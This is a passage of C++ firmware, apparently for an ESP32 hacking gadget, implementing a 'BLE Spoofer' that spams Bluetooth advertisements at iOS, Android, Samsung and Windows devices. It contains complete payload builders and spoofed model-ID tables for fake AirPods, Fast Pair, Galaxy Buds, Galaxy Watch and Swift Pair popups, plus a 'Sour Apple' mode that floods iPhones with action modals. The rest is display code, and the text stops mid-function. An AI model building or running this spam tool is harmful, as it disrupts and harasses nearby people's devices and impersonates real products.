// ===========================================================================
// HailCat BleSpoofer - split out of bluetooth_attacks.cpp (Stage 3, Part C).
// Body is verbatim, including the namespace wrapper.
#include "bluetooth_attacks.h"
#include "ble/ble_common.h"
#include "shared.h"
#include "touch_buttons.h"
#include "utils.h"
#include "icon.h"
#include "nrf24_config.h"
#include "spi_manager.h"
#include "wp_loot_viewer.h"
#include <BLEDevice.h>
#include <BLEAdvertising.h>
#include <SPI.h>
#include <WiFi.h>
#include <SD.h>
#include "esp_gap_ble_api.h"
#include "esp_bt_main.h"
#include "esp_bt.h"
#include "esp_wifi.h"

// ===========================================================================

// ═══════════════════════════════════════════════════════════════════════════
// BLE SPOOFER - Multi-Platform BLE Spam Engine
// Targets: Apple iOS, Google Android, Samsung Galaxy, Microsoft Windows
// 7 Modes: Apple Popup, Sour Apple, Fast Pair, Samsung Buds,
//          Samsung Watch, Swift Pair, CHAOS (rotates all)
// Created: 2026-02-14 - Full rebuild with multi-platform support
// ═══════════════════════════════════════════════════════════════════════════

namespace BleSpoofer {

// ═══════════════════════════════════════════════════════════════════════════
// SPAM MODES
// ═══════════════════════════════════════════════════════════════════════════

enum SpamMode {
    MODE_APPLE_POPUP = 0,
    MODE_SOUR_APPLE,
    MODE_FAST_PAIR,
    MODE_SAMSUNG_BUDS,
    MODE_SAMSUNG_WATCH,
    MODE_SWIFT_PAIR,
    MODE_CHAOS,
    MODE_COUNT  // 7
};

static const char* MODE_NAMES[] = {
    "APPLE POPUP",
    "SOUR APPLE",
    "FAST PAIR",
    "SAMSUNG BUDS",
    "SAMSUNG WATCH",
    "SWIFT PAIR",
    "CHAOS"
};

static const char* MODE_TARGETS[] = {
    "iOS",
    "iOS",
    "Android",
    "Android",
    "Android",
    "Windows",
    "ALL"
};

// ═══════════════════════════════════════════════════════════════════════════
// APPLE POPUP - Proximity Pairing (Type 0x07)
// Triggers "Your [Device] is nearby" popup on iPhones/iPads
// Model byte at offset 7 in proximity pairing payload
// ═══════════════════════════════════════════════════════════════════════════

#define APPLE_COUNT 20

static const uint8_t APPLE_MODELS[APPLE_COUNT] = {
    0x02,  // AirPods
    0x0E,  // AirPods Pro
    0x0A,  // AirPods Max
    0x0F,  // AirPods Gen 2
    0x13,  // AirPods Gen 3
    0x14,  // AirPods Pro Gen 2
    0x19,  // AirPods 4
    0x24,  // AirPods Max USB-C
    0x03,  // PowerBeats 3
    0x0B,  // PowerBeats Pro
    0x0C,  // Beats Solo Pro
    0x11,  // Beats Studio Buds
    0x10,  // Beats Flex
    0x05,  // BeatsX
    0x06,  // Beats Solo 3
    0x09,  // Beats Studio 3
    0x17,  // Beats Studio Pro
    0x12,  // Beats Fit Pro
    0x16,  // Beats Studio Buds+
    0x1C   // PowerBeats Pro 2
};

static const char* APPLE_NAMES[APPLE_COUNT] = {
    "AirPods",
    "AirPods Pro",
    "AirPods Max",
    "AirPods Gen2",
    "AirPods Gen3",
    "AirPods Pro2",
    "AirPods 4",
    "AirPods MaxC",
    "PowerBeats3",
    "PowerBeatsPro",
    "Solo Pro",
    "Studio Buds",
    "Beats Flex",
    "BeatsX",
    "Beats Solo3",
    "Beats Studio3",
    "Studio Pro",
    "Beats FitPro",
    "Studio Buds+",
    "PBeatsPro2"
};

// ═══════════════════════════════════════════════════════════════════════════
// SOUR APPLE - Nearby Action (Type 0x0F)
// Floods iOS with random action modals (WiFi, AirDrop, HomeKit, etc.)
// ═══════════════════════════════════════════════════════════════════════════

#define SOUR_APPLE_COUNT 14

static const uint8_t SOUR_APPLE_TYPES[SOUR_APPLE_COUNT] = {
    0x01,  // Setup New iPhone
    0x02,  // Transfer Number
    0x05,  // AirDrop
    0x06,  // HomeKit
    0x09,  // WiFi Password
    0x0D,  // AirPlay
    0x14,  // AppleTV Setup
    0x1E,  // Handoff
    0x20,  // Setup AppleTV
    0x27,  // Setup Device
    0x2B,  // Connect to WiFi
    0x2D,  // Apple Vision Pro
    0x2F,  // HomePod Setup
    0xC0   // Setup Nearby
};

static const char* SOUR_APPLE_NAMES[SOUR_APPLE_COUNT] = {
    "New iPhone",
    "Transfer #",
    "AirDrop",
    "HomeKit",
    "WiFi Pass",
    "AirPlay",
    "AppleTV",
    "Handoff",
    "Setup ATV",
    "Setup Dev",
    "WiFi Net",
    "VisionPro",
    "HomePod",
    "Nearby"
};

// ═══════════════════════════════════════════════════════════════════════════
// GOOGLE FAST PAIR (Service UUID 0xFE2C)
// Triggers "Device ready to pair" notification on Android
// 3-byte Model ID determines device name/image in popup
// ═══════════════════════════════════════════════════════════════════════════

#define FAST_PAIR_COUNT 15

static const uint8_t FAST_PAIR_MODELS[FAST_PAIR_COUNT][3] = {
    {0xD9, 0x93, 0x30},  // Pixel Buds Pro
    {0x82, 0x1F, 0x66},  // Pixel Buds A-Series
    {0x71, 0x7F, 0x41},  // Pixel Buds
    {0xF5, 0x24, 0x94},  // Sony WH-1000XM4
    {0xF0, 0x09, 0x17},  // Sony WH-1000XM5
    {0x01, 0x00, 0x06},  // Bose NC 700
    {0xEF, 0x44, 0x63},  // Bose QC Ultra
    {0x03, 0x1E, 0x06},  // JBL Flip 6
    {0x92, 0xB2, 0x5E},  // JBL Live Pro 2
    {0x1E, 0x89, 0xA7},  // Razer Hammerhead
    {0x02, 0xAA, 0x91},  // Jabra Elite 75t
    {0x2D, 0x7A, 0x23},  // Nothing Ear (1)
    {0xD4, 0x46, 0xA7},  // Sony LinkBuds S
    {0x72, 0xEF, 0x62},  // Samsung Galaxy Buds FE
    {0xF5, 0x8D, 0x14}   // JBL Buds Pro
};

static const char* FAST_PAIR_NAMES[FAST_PAIR_COUNT] = {
    "Pixel BudsPro",
    "Pixel BudsA",
    "Pixel Buds",
    "Sony XM4",
    "Sony XM5",
    "Bose NC700",
    "Bose QC Ultra",
    "JBL Flip 6",
    "JBL LivePro2",
    "Razer HH",
    "Jabra 75t",
    "Nothing Ear1",
    "Sony LinkBuds",
    "Galaxy BudFE",
    "JBL BudsPro"
};

// ═══════════════════════════════════════════════════════════════════════════
// SAMSUNG BUDS (Company ID 0x0075)
// Triggers Samsung EasySetup pairing popup on Galaxy phones
// 3-byte Device ID split with 0x01 separator in packet
// ═══════════════════════════════════════════════════════════════════════════

#define SAMSUNG_BUDS_COUNT 20

static const uint8_t SAMSUNG_BUDS_IDS[SAMSUNG_BUDS_COUNT][3] = {
    {0xEE, 0x7A, 0x01},  // Galaxy Buds (2019)
    {0x9B, 0x7A, 0x01},  // Galaxy Buds+
    {0x9B, 0x7A, 0x02},  // Galaxy Buds+ Black
    {0x4E, 0x85, 0x01},  // Galaxy Buds Live
    {0x4E, 0x85, 0x02},  // Galaxy Buds Live Black
    {0x4E, 0x85, 0x03},  // Galaxy Buds Live White
    {0xA7, 0x2F, 0x01},  // Galaxy Buds Pro
    {0xA7, 0x2F, 0x02},  // Galaxy Buds Pro Silver
    {0xA7, 0x2F, 0x03},  // Galaxy Buds Pro Violet
    {0x74, 0x87, 0x01},  // Galaxy Buds2
    {0x74, 0x87, 0x02},  // Galaxy Buds2 White
    {0x74, 0x87, 0x03},  // Galaxy Buds2 Purple
    {0xAE, 0x59, 0x01},  // Galaxy Buds2 Pro
    {0xAE, 0x59, 0x02},  // Galaxy Buds2 Pro White
    {0xAE, 0x59, 0x03},  // Galaxy Buds2 Pro Gray
    {0x53, 0xD4, 0x01},  // Galaxy Buds FE
    {0x53, 0xD4, 0x02},  // Galaxy Buds FE White
    {0xB6, 0xC4, 0x01},  // Galaxy Buds3
    {0xB6, 0xC4, 0x02},  // Galaxy Buds3 Pro
    {0x11, 0xA0, 0x01}   // Galaxy Buds+ Rose
};

static const char* SAMSUNG_BUDS_NAMES[SAMSUNG_BUDS_COUNT] = {
    "Galaxy Buds",
    "Galaxy Buds+",
    "Buds+ Black",
    "Buds Live",
    "Buds Live B",
    "Buds Live W",
    "Buds Pro",
    "Buds Pro S",
    "Buds Pro V",
    "Buds2",
    "Buds2 White",
    "Buds2 Purple",
    "Buds2 Pro",
    "Buds2 Pro W",
    "Buds2 Pro G",
    "Buds FE",
    "Buds FE W",
    "Buds3",
    "Buds3 Pro",
    "Buds+ Rose"
};

// Samsung Buds fixed header and tail bytes for EasySetup protocol
static const uint8_t SAMSUNG_BUDS_HDR[] = {0x42, 0x09, 0x81, 0x02, 0x14, 0x15, 0x03, 0x21, 0x01, 0x09};
static const uint8_t SAMSUNG_BUDS_TAIL[] = {0x06, 0x3C, 0x94, 0x8E, 0x00, 0x00, 0x00, 0x00, 0xC7, 0x00};

// ═══════════════════════════════════════════════════════════════════════════
// SAMSUNG WATCH (Company ID 0x0075)
// Triggers Samsung Watch pairing popup on Galaxy phones
// 1-byte Watch Model ID
// ═══════════════════════════════════════════════════════════════════════════

#define SAMSUNG_WATCH_COUNT 25

static const uint8_t SAMSUNG_WATCH_IDS[SAMSUNG_WATCH_COUNT] = {
    0x01,  // Galaxy Watch4 40mm
    0x02,  // Galaxy Watch4 44mm
    0x03,  // Galaxy Watch4 Classic 42mm
    0x04,  // Galaxy Watch4 Classic 46mm
    0x05,  // Galaxy Watch5 40mm
    0x06,  // Galaxy Watch5 44mm
    0x07,  // Galaxy Watch5 Pro 45mm
    0x08,  // Galaxy Watch6 40mm
    0x09,  // Galaxy Watch6 44mm
    0x0A,  // Galaxy Watch6 Classic 43mm
    0x0B,  // Galaxy Watch6 Classic 47mm
    0x0C,  // Galaxy Watch FE
    0x0D,  // Galaxy Watch Ultra
    0x0E,  // Galaxy Watch4 LTE
    0x0F,  // Galaxy Watch5 LTE
    0x10,  // Galaxy Watch6 LTE
    0x11,  // Galaxy Watch Active2 40mm
    0x12,  // Galaxy Watch Active2 44mm
    0x13,  // Galaxy Watch3 41mm
    0x14,  // Galaxy Watch3 45mm
    0x15,  // Galaxy Watch3 Active 41mm
    0x16,  // Galaxy Fit2
    0x17,  // Galaxy Fit3
    0x18,  // Galaxy Watch7 40mm
    0x19   // Galaxy Watch7 44mm
};

static const char* SAMSUNG_WATCH_NAMES[SAMSUNG_WATCH_COUNT] = {
    "Watch4 40",
    "Watch4 44",
    "Watch4C 42",
    "Watch4C 46",
    "Watch5 40",
    "Watch5 44",
    "Watch5 Pro",
    "Watch6 40",
    "Watch6 44",
    "Watch6C 43",
    "Watch6C 47",
    "Watch FE",
    "Watch Ultra",
    "Watch4 LTE",
    "Watch5 LTE",
    "Watch6 LTE",
    "Active2 40",
    "Active2 44",
    "Watch3 41",
    "Watch3 45",
    "Watch3A 41",
    "Fit2",
    "Fit3",
    "Watch7 40",
    "Watch7 44"
};

// Samsung Watch fixed header for pairing protocol
static const uint8_t SAMSUNG_WATCH_HDR[] = {0x01, 0x00, 0x02, 0x00, 0x01, 0x01, 0xFF, 0x00, 0x00, 0x43};

// ═══════════════════════════════════════════════════════════════════════════
// MICROSOFT SWIFT PAIR (Company ID 0x0006)
// Triggers "New Bluetooth device found" on Windows 10/11
// Device name as ASCII string in advertisement
// ═══════════════════════════════════════════════════════════════════════════

#define SWIFT_PAIR_COUNT 10

static const char* SWIFT_PAIR_NAMES[SWIFT_PAIR_COUNT] = {
    "HH Speaker",
    "BT Mouse",
    "BT Keyboard",
    "Headphones",
    "Controller",
    "Earbuds",
    "Smart Watch",
    "Fitness",
    "BT Adapter",
    "Soundbar"
};

// ═══════════════════════════════════════════════════════════════════════════
// DEVICE COUNTS PER MODE
// ═══════════════════════════════════════════════════════════════════════════

static const int MODE_DEVICE_COUNTS[] = {
    APPLE_COUNT,          // 20
    SOUR_APPLE_COUNT,     // 14
    FAST_PAIR_COUNT,      // 15
    SAMSUNG_BUDS_COUNT,   // 20
    SAMSUNG_WATCH_COUNT,  // 25
    SWIFT_PAIR_COUNT,     // 10
    0                     // CHAOS uses all
};

// ═══════════════════════════════════════════════════════════════════════════
// STATE VARIABLES
// ═══════════════════════════════════════════════════════════════════════════

static bool initialized = false;
static volatile bool spamming = false;
static bool exitRequested = false;
static volatile int currentMode = MODE_APPLE_POPUP;
static int initialMode = -1;

static volatile uint32_t packetCount = 0;
static volatile uint32_t rateWindowCount = 0;
static volatile uint16_t currentRate = 0;

// Per-mode device index (persists when switching modes)
static volatile int deviceIndex[MODE_COUNT] = {0};
static int chaosStep = 0;

// ═══════════════════════════════════════════════════════════════════════════
// DUAL-CORE TASK MANAGEMENT
// Core 0: BLE broadcast engine (doBroadcast loop)
// Core 1: Display + touch (Arduino main loop)
// ═══════════════════════════════════════════════════════════════════════════

static TaskHandle_t spamTaskHandle = NULL;
static volatile bool spamTaskRunning = false;

// ═══════════════════════════════════════════════════════════════════════════
// SCROLLING BROADCAST LOG
// ═══════════════════════════════════════════════════════════════════════════

#define SP_LOG_MAX_LINES 12
#define SP_LOG_LINE_HEIGHT 12
#define SP_LOG_START_Y SCALE_Y(95)
#define SP_LOG_END_Y (tft.height() - 80)

static char logLines[SP_LOG_MAX_LINES][42];  // Fixed char buffers (no heap alloc)
static uint16_t logColors[SP_LOG_MAX_LINES];
static volatile int logCount = 0;
static volatile bool logDirty = false;  // Core 0 sets via addLogEntry, Core 1 reads in drawLog

// ═══════════════════════════════════════════════════════════════════════════
// SKULL ANIMATION - 2 rows of 8 (matches BLE Jammer pattern)
// ═══════════════════════════════════════════════════════════════════════════

#define SP_SKULL_Y (SCREEN_HEIGHT - 48)
#define SP_SKULL_ROWS 1
#define SP_SKULL_ROW_SPACING 15
#define SP_SKULL_NUM 8

static int skullFrame = 0;
static const unsigned char* spSkulls[SP_SKULL_NUM] = {
    bitmap_icon_skull_wifi,
    bitmap_icon_skull_bluetooth,
    bitmap_icon_skull_jammer,
    bitmap_icon_skull_subghz,
    bitmap_icon_skull_ir,
    bitmap_icon_skull_tools,
    bitmap_icon_skull_setting,
    bitmap_icon_skull_about
};

// ═══════════════════════════════════════════════════════════════════════════
// ICON BAR - 6 icons
// Back(10) | Toggle(60) | PrevMode(105) | NextMode(140) | PrevDev(180) | NextDev(215)
// ═══════════════════════════════════════════════════════════════════════════

#define SP_ICON_SIZE 16
#define SP_ICON_NUM 6

static const int spIconX[SP_ICON_NUM] = {10, 60, 105, 140, 180, 215};
static const unsigned char* spIcons[SP_ICON_NUM] = {
    bitmap_icon_go_back,           // 0: Back/Exit
    bitmap_icon_start,             // 1: Toggle spam ON/OFF
    bitmap_icon_sort_down_minus,   // 2: Previous mode
    bitmap_icon_sort_up_plus,      // 3: Next mode
    bitmap_icon_LEFT,              // 4: Previous device
    bitmap_icon_RIGHT              // 5: Next device
};

static unsigned long lastDisplayUpdate = 0;

// ═══════════════════════════════════════════════════════════════════════════
// HELPER FUNCTIONS
// ═══════════════════════════════════════════════════════════════════════════

static int getDeviceCount(int mode) {
    if (mode < 0 || mode >= MODE_COUNT) return 0;
    return MODE_DEVICE_COUNTS[mode];
}

static const char* getDeviceName(int mode, int idx) {
    switch (mode) {
        case MODE_APPLE_POPUP:   return (idx >= 0 && idx < APPLE_COUNT) ? APPLE_NAMES[idx] : "?";
        case MODE_SOUR_APPLE:    return (idx >= 0 && idx < SOUR_APPLE_COUNT) ? SOUR_APPLE_NAMES[idx] : "?";
        case MODE_FAST_PAIR:     return (idx >= 0 && idx < FAST_PAIR_COUNT) ? FAST_PAIR_NAMES[idx] : "?";
        case MODE_SAMSUNG_BUDS:  return (idx >= 0 && idx < SAMSUNG_BUDS_COUNT) ? SAMSUNG_BUDS_NAMES[idx] : "?";
        case MODE_SAMSUNG_WATCH: return (idx >= 0 && idx < SAMSUNG_WATCH_COUNT) ? SAMSUNG_WATCH_NAMES[idx] : "?";
        case MODE_SWIFT_PAIR:    return (idx >= 0 && idx < SWIFT_PAIR_COUNT) ? SWIFT_PAIR_NAMES[idx] : "?";
        case MODE_CHAOS:         return "CHAOS";
        default:                 return "?";
    }
}

// ═══════════════════════════════════════════════════════════════════════════
// PAYLOAD GENERATORS
// ═══════════════════════════════════════════════════════════════════════════

// Apple Proximity Pairing (Type 0x07) - triggers iOS "nearby device" popup
static void getApplePopupPayload(BLEAdvertisementData& advData, int idx) {
    uint8_t pkt[31];
    pkt[0]  = 0x1E;  // AD Length (30 bytes follow)
    pkt[1]  = 0xFF;  // Manufacturer Specific Data
    pkt[2]  = 0x4C;  // Apple Inc (low byte)
    pkt[3]  = 0x00;  // Apple Inc (high byte)
    pkt[4]  = 0x07;  // Proximity Pairing type
    pkt[5]  = 0x19;  // Data length (25)
    pkt[6]  = 0x07;  // Prefix
    pkt[7]  = APPLE_MODELS[idx % APPLE_COUNT];  // Model byte
    pkt[8]  = 0x20;  // Common
    pkt[9]  = 0x75;  // Status
    pkt[10] = 0xAA;  // Battery
    pkt[11] = 0x30;  // Case
    pkt[12] = 0x01;  // Lid
    pkt[13] = 0x00;  // Color
    pkt[14] = 0x00;
    // Fill remaining 16 bytes with random data (makes each packet unique)
    esp_fill_random(&pkt[15], 16);
    advData.addData(std::string((char*)pkt, 31));
}

// Sour Apple Nearby Action (Type 0x0F) - floods iOS with action modals
static void getSourApplePayload(BLEAdvertisementData& advData, int typeIdx) {
    uint8_t pkt[17];
    int i = 0;
    pkt[i++] = 16;    // AD Length (16 bytes follow)
    pkt[i++] = 0xFF;  // Manufacturer Specific Data
    pkt[i++] = 0x4C;  // Apple Inc
    pkt[i++] = 0x00;
    pkt[i++] = 0x0F;  // Nearby Action type
    pkt[i++] = 0x05;  // Length
    pkt[i++] = 0xC1;  // Action flags
    pkt[i++] = SOUR_APPLE_TYPES[typeIdx % SOUR_APPLE_COUNT];
    // Random authentication tag (3 bytes)
    esp_fill_random(&pkt[i], 3);
    i += 3;
    pkt[i++] = 0x00;
    pkt[i++] = 0x00;
    pkt[i++] = 0x10;
    // Random tail (3 bytes)
    esp_fill_random(&pkt[i], 3);
    advData.addData(std::string((char*)pkt, 17));
}

// Google Fast Pair (Service UUID 0xFE2C) - triggers Android pairing notification
static void getFastPairPayload(BLEAdvertisementData& advData, int idx) {
    uint8_t pkt[14];
    int i = 0;
    // Flags AD structure
    pkt[i++] = 0x02;  // Length
    pkt[i++] = 0x01;  // Flags type
    pkt[i++] = 0x06;  // General Discoverable + BR/EDR Not Supported
    // Complete List of 16-bit Service UUIDs
    pkt[i++] = 0x03;  // Length
    pkt[i++] = 0x03;  // Complete 16-bit UUID list type
    pkt[i++] = 0x2C;  // FE2C (little-endian low)
    pkt[i++] = 0xFE;  // FE2C (little-endian high)
    // Service Data (FE2C + 3-byte Model ID)
    pkt[i++] = 0x06;  // Length
    pkt[i++] = 0x16;  // Service Data type
    pkt[i++] = 0x2C;  // FE2C (little-endian low)
    pkt[i++] = 0xFE;  // FE2C (little-endian high)
    const uint8_t* model = FAST_PAIR_MODELS[idx % FAST_PAIR_COUNT];
    pkt[i++] = model[0];
    pkt[i++] = model[1];
    pkt[i++] = model[2];
    advData.addData(std::string((char*)pkt, 14));
}

// Samsung Galaxy Buds (Company ID 0x0075) - triggers Samsung EasySetup popup
static void getSamsungBudsPayload(BLEAdvertisementData& advData, int idx) {
    uint8_t pkt[31];
    int i = 0;
    // Flags
    pkt[i++] = 0x02;
    pkt[i++] = 0x01;
    pkt[i++] = 0x06;
    // Manufacturer Specific Data
    pkt[i++] = 0x1B;  // AD Length = 27 bytes follow
    pkt[i++] = 0xFF;  // Manufacturer Specific Data type
    pkt[i++] = 0x75;  // Samsung company ID (low)
    pkt[i++] = 0x00;  // Samsung company ID (high)
    // Fixed EasySetup header (10 bytes)
    memcpy(&pkt[i], SAMSUNG_BUDS_HDR, 10);
    i += 10;
    // Device ID with 0x01 separator (4 bytes from 3-byte ID)
    const uint8_t* id = SAMSUNG_BUDS_IDS[idx % SAMSUNG_BUDS_COUNT];
    pkt[i++] = id[0];
    pkt[i++] = id[1];
    pkt[i++] = 0x01;  // Separator
    pkt[i++] = id[2];
    // Fixed EasySetup tail (10 bytes)
    memcpy(&pkt[i], SAMSUNG_BUDS_TAIL, 10);
    i += 10;
    advData.addData(std::string((char*)pkt, 31));
}

// Samsung Galaxy Watch (Company ID 0x0075) - triggers Samsung Watch pairing popup
static void getSamsungWatchPayload(BLEAdvertisementData& advData, int idx) {
    uint8_t pkt[18];
    int i = 0;
    // Flags
    pkt[i++] = 0x02;
    pkt[i++] = 0x01;
    pkt[i++] = 0x06;
    // Manufacturer Specific Data
    pkt[i++] = 0x0E;  // AD Length = 14 bytes follow
    pkt[i++] = 0xFF;  // Manufacturer Specific Data type
    pkt[i++] = 0x75;  // Samsung company ID (low)
    pkt[i++] = 0x00;  // Samsung company ID (high)
    // Fixed watch pairing header (10 bytes)
    memcpy(&pkt[i], SAMSUNG_WATCH_HDR, 10);
    i += 10;
    // Watch model ID (1 byte)
    pkt[i++] = SAMSUNG_WATCH_IDS[idx % SAMSUNG_WATCH_COUNT];
    advData.addData(std::string((char*)pkt, 18));
}

// Microsoft Swift Pair (Company ID 0x0006) - triggers Windows "device found" popup
static void getSwiftPairPayload(BLEAdvertisementData& advData, int idx) {
    const char* name = SWIFT_PAIR_NAMES[idx % SWIFT_PAIR_COUNT];
    int nameLen = strlen(name);
    if (nameLen > 20) nameLen = 20;  // Stay within 31-byte total limit

    uint8_t pkt[31];
    int i = 0;
    // Flags
    pkt[i++] = 0x02;
    pkt[i++] = 0x01;
    pkt[i++] = 0x06;
    // Manufacturer Specific Data
    pkt[i++] = (uint8_t)(6 + nameLen);  // AD Length
    pkt[i++] = 0xFF;  // Manufacturer Specific Data type
    pkt[i++] = 0x06;  // Microsoft company ID (low)
    pkt[i++] = 0x00;  // Microsoft company ID (high)
    pkt[i++] = 0x03;  // Swift Pair beacon type
    pkt[i++] = 0x00;  // Sub-scenario: LE only
    pkt[i++] = 0x80;  // Display name flag
    // Device name as ASCII
    memcpy(&pkt[i], name, nameLen);
    i += nameLen;
    advData.addData(std::string((char*)pkt, i));
}


// ═══════════════════════════════════════════════════════════════════════════
// UI DRAWING FUNCTIONS — Enhanced HailCat Visual Suite
// FreeFont titles, double-border frames, skull watermark, gradient bars,
// pulsing status, activity EQ, broadcast flash effects
// ═══════════════════════════════════════════════════════════════════════════

// Free Fonts are included via TFT_eSPI when LOAD_GFXFF is enabled
// Available: FreeMonoBold9pt7b, FreeMonoBold12pt7b, FreeMonoBold18pt7b

// Activity EQ bars — 16 skinny bars that bounce with broadcast activity
#define SP_EQ_BARS 16
#define SP_EQ_HEIGHT 22
#define SP_EQ_Y (SCREEN_HEIGHT - 73)       // Just above skulls
#define SP_EQ_X 12
#define SP_EQ_WIDTH (SCREEN_WIDTH - 24)
static uint8_t eqHeat[SP_EQ_BARS] = {0};

// Pulsing status blink state
static bool statusBlink = false;

// Helper: draw centered FreeFont text
static void spDrawFreeFont(int y, const char* text, uint16_t color, const GFXfont* font) {
    tft.setFreeFont(font);
    tft.setTextColor(color, TFT_BLACK);
    int w = tft.textWidth(text);
    int x = (SCREEN_WIDTH - w) / 2;
    if (x < 0) x = 0;
    tft.setCursor(x, y);
    tft.print(text);
    tft.setFreeFont(NULL);
}

// Helper: gradient color from cyan to hot pink (ratio 0.0 → 1.0)
static uint16_t spGradientColor(float ratio) {
    if (ratio > 1.0f) ratio = 1.0f;
    if (ratio < 0.0f) ratio = 0.0f;
    uint8_t r = (uint8_t)(ratio * 255);
    uint8_t g = 207 - (uint8_t)(ratio * (207 - 28));
    uint8_t b = 255 - (uint8_t)(ratio * (255 - 82));
    return tft.color565(r, g, b);
}

static void drawIconBar() {
    tft.drawLine(0, ICON_BAR_TOP, SCREEN_WIDTH, ICON_BAR_TOP, HALEHOUND_MAGENTA);
    tft.fillRect(0, ICON_BAR_Y, SCREEN_WIDTH, ICON_BAR_H, HALEHOUND_GUNMETAL);
    for (int i = 0; i < SP_ICON_NUM; i++) {
        uint16_t color = HALEHOUND_MAGENTA;
        if (i == 1 && spamming) color = HALEHOUND_HOTPINK;  // Toggle icon hot when active
        tft.drawBitmap(spIconX[i], ICON_BAR_Y, spIcons[i], SP_ICON_SIZE, SP_ICON_SIZE, color);
    }
    tft.drawLine(0, ICON_BAR_BOTTOM, SCREEN_WIDTH, ICON_BAR_BOTTOM, HALEHOUND_HOTPINK);
}

static void drawHeader() {
    tft.fillRect(0, 40, SCREEN_WIDTH, SCALE_Y(92) - 40, TFT_BLACK);

    // Skull watermark behind header (subtle dark cyan)
    tft.drawBitmap(180, 40, bitmap_icon_skull_bluetooth, 16, 16, tft.color565(0, 30, 40));

    // Title — StellaMystica with glitch effect
    drawGlitchText(SCALE_Y(60), "BLE SPOOFER", fontStatus());

    // Status — pulsing when active
    tft.setTextSize(1);
    if (spamming) {
        statusBlink = !statusBlink;
        uint16_t statusColor = statusBlink ? HALEHOUND_HOTPINK : tft.color565(200, 50, 100);
        tft.setTextColor(statusColor, TFT_BLACK);
        tft.setCursor(88, SCALE_Y(68));
        tft.print(">> ACTIVE <<");
    } else {
        tft.setTextColor(HALEHOUND_GUNMETAL, TFT_BLACK);
        tft.setCursor(95, SCALE_Y(68));
        tft.print("- IDLE -");
    }

    // Mode — in rounded double-border frame
    tft.drawRoundRect(5, SCALE_Y(74), GRAPH_PADDED_W, 16, 3, HALEHOUND_VIOLET);
    tft.drawRoundRect(6, SCALE_Y(75), GRAPH_PADDED_W - 2, 14, 2, HALEHOUND_GUNMETAL);
    tft.setTextColor(HALEHOUND_MAGENTA, TFT_BLACK);
    tft.setCursor(10, SCALE_Y(78));
    tft.printf(" %s", MODE_NAMES[currentMode]);

    // Device name + platform target on right side of frame
    if (currentMode == MODE_CHAOS) {
        tft.setCursor(150, SCALE_Y(78));
        tft.setTextColor(HALEHOUND_HOTPINK, TFT_BLACK);
        tft.print("[ALL]");
    } else {
        int devCount = getDeviceCount(currentMode);
        if (devCount > 0) {
            // Truncate device name to fit
            char devBuf[22];
            snprintf(devBuf, sizeof(devBuf), "%s", getDeviceName(currentMode, deviceIndex[currentMode]));
            tft.setCursor(130, SCALE_Y(78));
            tft.setTextColor(HALEHOUND_VIOLET, TFT_BLACK);
            tft.print(devBuf);
        }
    }

    tft.drawLine(0, SCALE_Y(92), SCREEN_WIDTH, SCALE_Y(92), HALEHOUND_HOTPINK);
}

static void addLogEntry(const char* text, uint16_t color) {
    // Scroll up if buffer is full
    if (logCount >= SP_LOG_MAX_LINES) {
        memmove(logLines[0], logLines[1], (SP_LOG_MAX_LINES - 1) * sizeof(logLines[0]));
        memmove(logColors, logColors + 1, (SP_LOG_MAX_LINES - 1) * sizeof(uint16_t));
        logCount = SP_LOG_MAX_LINES - 1;
    }

    strncpy(logLines[logCount], text, sizeof(logLines[0]) - 1);
    logLines[logCount][sizeof(logLines[0]) - 1] = '\0';
    logColors[logCount] = color;
    logCount++;
    logDirty = true;  // Display update happens in loop() at 10fps
}

// Redraw log area — only called from display update section (10fps)
static void drawLog() {
    if (!logDirty) return;
    logDirty = false;

    tft.fillRect(0, SP_LOG_START_Y, SCREEN_WIDTH, SP_LOG_END_Y - SP_LOG_START_Y, TFT_BLACK);

    // Subtle skull watermark behind log (very dark)
    tft.drawBitmap(112, 155, bitmap_icon_skull_bluetooth, 16, 16, tft.color565(0, 18, 25));

    tft.setTextSize(1);
    for (int i = 0; i < logCount; i++) {
        tft.setTextColor(logColors[i], TFT_BLACK);
        tft.setCursor(3, SP_LOG_START_Y + i * SP_LOG_LINE_HEIGHT);
        tft.print(logLines[i]);
    }
}

// ═══════════════════════════════════════════════════════════════════════════
// ACTIVITY EQUALIZER — 16 bars that react to broadcast activity
// Cyan-to-hot-pink gradient, bounces when spamming, decays when idle
// ═══════════════════════════════════════════════════════════════════════════

static void updateEqHeat() {
    if (spamming) {
        // Spike random bars on each frame — simulates broadcast energy
        for (int i = 0; i < SP_EQ_BARS; i++) {
            // Each bar has a chance to spike
            if (random(100) < 60) {
                int spike = 60 + random(65);  // 60-124
                eqHeat[i] = (eqHeat[i] + spike) / 2;
            } else {
                // Gentle decay
                eqHeat[i] = eqHeat[i] * 3 / 4;
            }
            if (eqHeat[i] > 124) eqHeat[i] = 124;
        }
    } else {
        // Fast decay when stopped
        for (int i = 0; i < SP_EQ_BARS; i++) {
            eqHeat[i] = eqHeat[i] / 2;
        }
    }
}

static void drawEqualizer() {
    updateEqHeat();

    int barWidth = SP_EQ_WIDTH / SP_EQ_BARS;
    int maxBarH = SP_EQ_HEIGHT - 4;

    // Clear EQ area
    tft.fillRect(SP_EQ_X - 1, SP_EQ_Y, SP_EQ_WIDTH + 2, SP_EQ_HEIGHT, TFT_BLACK);

    // Frame around EQ
    tft.drawRect(SP_EQ_X - 2, SP_EQ_Y - 1, SP_EQ_WIDTH + 4, SP_EQ_HEIGHT + 2, HALEHOUND_GUNMETAL);

    bool hasHeat = false;
    for (int i = 0; i < SP_EQ_BARS; i++) {
        if (eqHeat[i] > 3) { hasHeat = true; break; }
    }

    if (!hasHeat && !spamming) {
        // Standby — tiny flat bars
        for (int i = 0; i < SP_EQ_BARS; i++) {
            int x = SP_EQ_X + (i * barWidth);
            int barH = 3 + (i % 3);
            int barY = SP_EQ_Y + SP_EQ_HEIGHT - barH - 2;
            tft.fillRect(x + 1, barY, barWidth - 2, barH, HALEHOUND_GUNMETAL);
        }
        return;
    }

    // Draw active bars with gradient
    for (int i = 0; i < SP_EQ_BARS; i++) {
        int x = SP_EQ_X + (i * barWidth);
        uint8_t heat = eqHeat[i];

        int barH = (heat * maxBarH) / 100;
        if (barH > maxBarH) barH = maxBarH;
        if (barH < 3) barH = 3;

        int barY = SP_EQ_Y + SP_EQ_HEIGHT - barH - 2;

        // Per-pixel gradient (cyan at bottom → hot pink at top)
        for (int y = 0; y < barH; y++) {
            float ratio = (float)y / (float)barH;
            float heatRatio = (float)heat / 124.0f;
            float r = ratio * (0.3f + heatRatio * 0.7f);
            if (r > 1.0f) r = 1.0f;
            uint16_t color = spGradientColor(r);
